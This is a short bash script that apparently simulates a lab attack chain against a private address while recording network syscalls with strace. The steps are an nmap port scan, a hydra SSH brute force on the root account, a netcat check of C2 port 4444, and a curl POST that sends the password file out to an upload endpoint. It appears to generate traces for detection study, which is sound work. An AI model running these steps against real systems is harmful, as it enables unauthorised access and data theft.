#!/bin/bash
set -u
OUT=/out
mkdir -p "$OUT"

# wait for HTTP + SSH
for i in $(seq 1 40); do
  curl -s http://10.77.250.10:8080/ >/dev/null 2>&1 && nc -z 10.77.250.10 22 >/dev/null 2>&1 && break
  sleep 1
done

strace -ttt -f -e trace=connect,getsockname -o "$OUT/strace_step1_recon.log"   nmap -sT -p 22,8080 10.77.250.10 >/dev/null 2>&1

printf 'wrongpass
labpass
' > /tmp/pass.txt
strace -ttt -f -e trace=connect,getsockname -o "$OUT/strace_step2_ssh.log"   hydra -l root -P /tmp/pass.txt -t 4 -f ssh://10.77.250.10 >/dev/null 2>&1

strace -ttt -f -e trace=connect,getsockname -o "$OUT/strace_step3_c2.log"   nc -zv 10.77.250.10 4444 >/dev/null 2>&1

strace -ttt -f -e trace=connect,getsockname -o "$OUT/strace_step4_exfil.log"   curl -s -X POST --data-binary @/tmp/pass.txt   http://10.77.250.10:8080/upload >/dev/null 2>&1

sleep 2
echo "steps done" > "$OUT/done.txt"
